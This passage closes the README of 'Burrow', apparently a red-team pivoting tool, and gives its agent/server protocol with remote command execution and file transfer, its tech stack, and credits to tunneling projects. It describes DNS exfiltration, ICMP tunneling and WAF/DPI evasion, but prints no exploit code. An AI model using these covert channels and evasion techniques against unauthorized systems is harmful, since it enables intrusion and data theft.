| `Space` / `←` / `→` | Toggle direction (local/remote) or protocol (tcp/udp) |
| `Enter` | Submit |
| `Esc` | Cancel |

---

## Protocol Reference

Binary frame format:

```
[type: 1 byte][length: 4 bytes big-endian][payload: length bytes]
```

Max payload: 1 MB. All structured payloads are JSON-encoded.

| Type | Hex | Direction | Description |
|------|-----|-----------|-------------|
| Handshake | `0x01` | Agent -> Server | Agent identification: hostname, OS, IPs, PID, version |
| HandshakeAck | `0x02` | Server -> Agent | Session ID assignment |
| TunnelRequest | `0x10` | Server -> Agent | Create a tunnel |
| TunnelAck | `0x11` | Agent -> Server | Tunnel creation result |
| TunnelClose | `0x12` | Either | Close a tunnel |
| RouteAdd | `0x20` | Server -> Agent | Add a network route |
| RouteRemove | `0x21` | Server -> Agent | Remove a network route |
| ListenerRequest | `0x30` | Server -> Agent | Create a listener |
| ListenerAck | `0x31` | Agent -> Server | Listener creation result |
| Ping | `0x40` | Server -> Agent | Keepalive request |
| Pong | `0x41` | Agent -> Server | Keepalive response |
| TunStart | `0x50` | Server -> Agent | Activate TUN mode on agent |
| TunStartAck | `0x51` | Agent -> Server | TUN activation result |
| TunStop | `0x52` | Server -> Agent | Deactivate TUN mode |
| ExecRequest | `0x60` | Server -> Agent | Remote command execution |
| ExecResponse | `0x61` | Agent -> Server | Command output |
| FileDownloadRequest | `0x70` | Server -> Agent | Download file from agent |
| FileDownloadResponse | `0x71` | Agent -> Server | File data |
| FileUploadRequest | `0x72` | Server -> Agent | Upload file to agent |
| FileUploadResponse | `0x73` | Agent -> Server | Upload confirmation |
| Error | `0xFF` | Either | Error message |

---

## Testing

```bash
go test ./...
```

24 packages, all passing.

---

## Tech Stack

| Package | Purpose |
|---------|---------|
| Go 1.24+ | Runtime |
| github.com/spf13/cobra | CLI framework |
| golang.org/x/crypto | X25519, ChaCha20-Poly1305, HKDF |
| github.com/hashicorp/yamux | Stream multiplexing for agent sessions |
| nhooyr.io/websocket | WebSocket transport |
| github.com/songgao/water | TUN interface |
| github.com/nicocha30/gvisor-ligolo | Userspace TCP/IP netstack |
| github.com/charmbracelet/bubbletea | Terminal UI framework |
| github.com/charmbracelet/lipgloss | Terminal styling |
| github.com/charmbracelet/bubbles | UI component library |
| github.com/miekg/dns | DNS and DoH tunnel transport |
| golang.org/x/net | ICMP transport |

---

## Acknowledgments

Burrow builds on ideas and techniques from several projects whose work deserves recognition:

- **[ligolo-ng](https://github.com/nicocha30/ligolo-ng)** by Nicolas Music — The TUN mode architecture, magic IP routing via the 240.0.0.0/4 reserved range, and the approach of using a userspace netstack on the agent side to terminate IP packets without kernel module dependencies. ligolo-ng demonstrated that a Go-based tunneling tool could provide full IP-level pivoting with a clean agent/server model.

- **[gvisor](https://github.com/google/gvisor)** by Google — The userspace TCP/IP stack that powers TUN mode's agent-side packet processing. Burrow uses the [gvisor-ligolo](https://github.com/nicocha30/gvisor-ligolo) fork maintained by the ligolo-ng author.

- **[tun2socks](https://github.com/xjasonlyu/tun2socks)** by xjasonlyu — The TUN-to-SOCKS conversion pattern. Burrow's TUN mode follows this approach: capture IP packets from a TUN interface, process them through a userspace network stack, and relay the resulting connections through the agent. This pattern enables full IP-level routing without requiring the agent to have kernel-level TUN support.

- **[reGeorg](https://github.com/sensepost/reGeorg)** by SensePost and **[Neo-reGeorg](https://github.com/L-codes/Neo-reGeorg)** by L — The HTTP tunnel transport design, where traffic is encapsulated in HTTP POST requests to traverse restrictive egress filtering. Burrow's `tunnel` module follows this pattern in basic mode. The secure mode (`-s`) draws from **[pivotnacci](https://github.com/blackarrowsec/pivotnacci)** by BlackArrow for AES-encrypted, cookie-based command encoding that evades WAFs and DPI.

- **[rpivot](https://github.com/klsecs/rpivot)** by Kaspersky Lab — The reverse HTTP pivot concept, where the agent initiates the connection outward through restrictive egress and the operator's tunnel client connects back through it. Burrow's HTTP tunnel reverse mode follows this pattern.

- **[dnscat2](https://github.com/iagox86/dnscat2)** by Ron Bowes/SpiderOak — The DNS tunneling concept: encoding data in DNS queries and TXT records to exfiltrate through networks that only permit DNS resolution. Burrow's DNS transport implements this technique with Burrow's own encryption layer.

- **[ptunnel-ng](https://github.com/aintel/ptunnel-ng)** — The ICMP tunneling concept: encoding data in ICMP echo request/reply payloads to communicate through networks that allow ping but block TCP/UDP. Burrow's ICMP transport implements this technique with its own session management and encryption.

- **[SocksOverRDP](https://github.com/nccgroup/SocksOverRDP)** by NCC Group — SOCKS proxying through constrained egress channels. Burrow's SOCKS5 implementation follows the same principle of routing arbitrary TCP connections through an established tunnel session.

- **[chisel](https://github.com/jpillora/chisel)** by Jaime Pillora — Reverse tunnel architecture, the concept of a single binary that handles both client and server roles with multiplexed connections over HTTP, and the proxy chaining concept for multi-hop pivoting. chisel is the closest conceptual ancestor to Burrow as a unified pivoting tool.

- **[ngrok](https://ngrok.com)** by Alan Shreve — The developer-friendly reverse tunnel pattern: exposing local services through a relay server with minimal configuration. Burrow's `tunnel reverse` command follows this convenience-oriented approach for reverse connectivity.

- **[yamux](https://github.com/hashicorp/yamux)** by HashiCorp — The session multiplexer that allows a single agent connection to carry many concurrent streams (tunnels, SOCKS5, TUN, TAP, file transfers) without head-of-line blocking.

- **[water](https://github.com/songgao/water)** by Song Gao — Cross-platform TUN/TAP interface library used for both the TUN and TAP virtual network devices.

- **[Charm](https://github.com/charmbracelet)** — The bubbletea, lipgloss, and bubbles libraries that power the interactive TUI.

## Stability Anchor

This codebase is anchored to commit **2b1de54** — the last verified stable state before regression cycle.

**Anchor commit:** `2b1de5422c78c8321162532def36906fce873857`

---

### Commercial Licensing, Audits & Advisory
Maintained by **loudmumble LLC** ([loudmumble.com](https://loudmumble.com)).  
Available for agentic AI & MCP security audits, sovereign local-first AI isolation pilots, custom security tooling, and commercial licensing inquiries: **dev@loudmumble.com**.
